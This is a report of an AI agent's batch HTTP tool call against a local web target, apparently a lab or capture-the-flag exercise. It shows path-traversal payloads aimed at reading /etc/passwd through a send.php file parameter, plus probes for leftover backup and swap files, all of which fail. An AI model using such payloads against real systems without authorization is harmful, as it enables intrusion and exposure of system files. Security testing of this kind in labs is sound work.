# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: path_traversal_backup_batch
- **Call ID**: 3KskUmDsA9ICQFcu8roY0PJCXC9

## Parameters

Parameter generation took **14.66s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "batch_do_http_request",
  "identifier": "path_traversal_backup_batch",
  "params": {
    "base-url": "http://127.0.0.1:32859",
    "method": "GET",
    "redirect-times": 0,
    "concurrent": 5,
    "timeout": 10
  }
}
<|TOOL_PARAM_paths_f47OJ|>
/send.php?file=../../etc/passwd
/send.php?file=../../../etc/passwd
/send.php?file=../style.css
/index.php~
/send.php.bak
/send.php~
/send.php.swp
/images/
/style.css
<|TOOL_PARAM_paths_END_f47OJ|>
``````````

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32859
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /send.php?file=../../etc/passwd
    /send.php?file=../../../etc/passwd
    /send.php?file=../style.css
    /index.php~
    /send.php.bak
    /send.php~
    /send.php.swp
    /images/
    /style.css
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 9
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [4/9] /index.php~ -> Status: 404, Size: 274 bytes
[info] [5/9] /send.php.bak -> Status: 404, Size: 274 bytes
[info] [2/9] /send.php?file=../../../etc/passwd -> Status: 302, Size: 18568 bytes
[info] [1/9] /send.php?file=../../etc/passwd -> Status: 302, Size: 18568 bytes
[info] [6/9] /send.php~ -> Status: 404, Size: 274 bytes
[info] [7/9] /send.php.swp -> Status: 404, Size: 274 bytes
[info] [8/9] /images/ -> Status: 403, Size: 277 bytes
[info] [3/9] /send.php?file=../style.css -> Status: 302, Size: 18568 bytes
[info] [9/9] /style.css -> Status: 200, Size: 41531 bytes
[info] === Batch Request Summary ===
[info] Total: 9, Success: 9, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3494322835.txt
[info] === Batch HTTP Request Results ===
Total Requests: 9
Successful: 9
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /index.php~
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.59 (Debian) Server at 127.0.0.1 Port 32859</address>
</body></html>


--- Request #5 ---
Path: /send.php.bak
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.59 (Debian) Server at 127.0.0.1 Port 32859</address>
</body></html>


--- Request #2 ---
Path: /send.php?file=../../../etc/passwd
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)

--- Request #1 ---
Path: /send.php?file=../../etc/passwd
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)

--- Request #6 ---
Path: /send.php~
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.59 (Debian) Server at 127.0.0.1 Port 32859</address>
</body></html>


--- Request #7 ---
Path: /send.php.swp
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.59 (Debian) Server at 127.0.0.1 Port 32859</address>
</body></html>


--- Request #8 ---
Path: /images/
Status: 403
Size: 277 bytes
HTTPS: false
Response:
HTTP/1.1 403 Forbidden
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 277

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>403 Forbidden</title>
</head><body>
<h1>Forbidden</h1>
<p>You don't have permission to access this resource.</p>
<hr>
<address>Apache/2.4.59 (Debian) Server at 127.0.0.1 Port 32859</address>
</body></html>


--- Request #3 ---
Path: /send.php?file=../style.css
Status: 302
Size: 18568 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo-light.svg" alt="Logo Light" />
               <img class="xc nm" src="images/logo-dark.svg" alt="Logo Dark" />
            </a>

            <button class="po rc" @click="navigationOpen = !navigationOpen">
               <span class="rc i pf re pd">
                  <span class="du-block h q vd yc">
                     <span class="rc i r s eh um tg te rd eb ml jl dl" :class="{ 'ue el': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl fl" :class="{ 'ue qr': !navigationOpen }"></span>
                     <span class="rc i r s eh um tg te rd eb ml jl gl" :class="{ 'ue hl': !navigationOpen }"></span>
                  </span>
                  <span class="du-block h q vd yc lf">
                     <span class="rc eh um tg ml jl el h na r ve yc" :class="{ 'sd dl': !navigationOpen }"></span>
                     <span class="rc eh um tg ml jl qr h s pa vd rd" :class="{ 'sd rr': !navigationOpen }"></span>
                  </span>
               </span>
            </button>

         </div>
         <div class="vd wo/4 sd qo f ho oo wf yf" :class="{ 'd hh rm sr td ud qg ug jc yh': navigationOpen }">
            <nav>
               <ul class="tc _o sf yo cg ep">
                  <li><a href="index.html" class="xl" :class="{ 'mk': page === 'home' }">Home</a></li>
                  <li><a href="index.html#features" class="xl">Features</a></li>
                  <li><a href="index.html#support" class="xl">Support</a></li>
               </ul>
            </nav>
            <div class="tc wf ig pb no">
               <div class="pc h io pa ra" :class="navigationOpen ? '!-ud-visible' : 'd'">
                  <label class="rc ab i">
                     <input type="checkbox" :value="darkMode" @change="darkMode = !darkMode" class="pf vd yc uk h r za ab" />

                     <svg :class="{ 'wn' : page === 'home', 'xh' : page === 'home' && stickyMenu }" class="th om" width="25" height="25" viewBox="0 0 25 25" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M12.0908 18.6363C10.3549 18.6363 8.69 17.9467 7.46249 16.7192C6.23497 15.4916 5.54537 13.8268 5.54537 12.0908C5.54537 10.3549 6.23497 8.69 7.46249 7.46249C8.69 6.23497 10.3549 5.54537 12.0908 5.54537C13.8268 5.54537 15.4916 6.23497 16.7192 7.46249C17.9467 8.69 18.6363 10.3549 18.6363 12.0908C18.6363 13.8268 17.9467 15.4916 16.7192 16.7192C15.4916 17.9467 13.8268 18.6363 12.0908 18.6363ZM12.0908 16.4545C13.2481 16.4545 14.358 15.9947 15.1764 15.1764C15.9947 14.358 16.4545 13.2481 16.4545 12.0908C16.4545 10.9335 15.9947 9.8236 15.1764 9.00526C14.358 8.18692 13.2481 7.72718 12.0908 7.72718C10.9335 7.72718 9.8236 8.18692 9.00526 9.00526C8.18692 9.8236 7.72718 10.9335 7.72718 12.0908C7.72718 13.2481 8.18692 14.358 9.00526 15.1764C9.8236 15.9947 10.9335 16.4545 12.0908 16.4545ZM10.9999 0.0908203H13.1817V3.36355H10.9999V0.0908203ZM10.9999 20
... (truncated)

--- Request #9 ---
Path: /style.css
Status: 200
Size: 41531 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Date: Sat, 12 Dec 2026 20:01:47 GMT
Server: Apache/2.4.59 (Debian)
Last-Modified: Fri, 10 Apr 2026 03:35:50 GMT
ETag: "a23b-64f12d44bb180"
Accept-Ranges: bytes
Vary: Accept-Encoding
Content-Type: text/css
Content-Length: 41531

/*!***************************************************************************************************************!*\
!*** css ./node_modules/css-loader/dist/cjs.js!./node_modules/postcss-loader/dist/cjs.js!./src/css/style.css ***!
\***************************************************************************************************************/@import "https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=Outfit:wght@300;400;500;600;700&display=swap";/*!********************************************************************************************************************************!*\
!*** css ./node_modules/css-loader/dist/cjs.js!./node_modules/postcss-loader/dist/cjs.js!./node_modules/swiper/swiper.min.css ***!
\********************************************************************************************************************************/@font-face{font-family:swiper-icons;src:url("data:application/font-woff;charset=utf-8;base64, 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");font-weight:400;font-style:normal}:root{--swiper-theme-color:#007aff}.swiper{margin-left:auto;margin-right:auto;position:relative;overflow:hidden;list-style:none;padding:0;z-index:1}.swiper-vertical>.swiper-wrapper{flex-direction:column}.swiper-wrapper{position:relative;width:100%;height:100%;z-index:1;display:flex;transition-property:transform;box-sizing:content-box}.swiper-android .swiper-slide,.swiper-wrapper{transform:translate3d(0px,0,0)}.swiper-pointer-events{touch-action:pan-y}.swiper-pointer-events.swiper-vertical{touch-action:pan-x}.swiper-slide{flex-shrink:0;width:100%;height:100%;position:relative;transition-property:transform}.swiper-slide-invisible-blank{visibility:hidden}.swi
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /index.php~                                        404      274       
[info] 5      /send.php.bak                                      404      274       
[info] 2      /send.php?file=../../../etc/passwd                 302      18568     
[info] 1      /send.php?file=../../etc/passwd                    302      18568     
[info] 6      /send.php~                                         404      274       
[info] 7      /send.php.swp                                      404      274       
[info] 8      /images/                                           403      277       
[info] 3      /send.php?file=../style.css                        302      18568     
[info] 9      /style.css                                         200      41531     
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
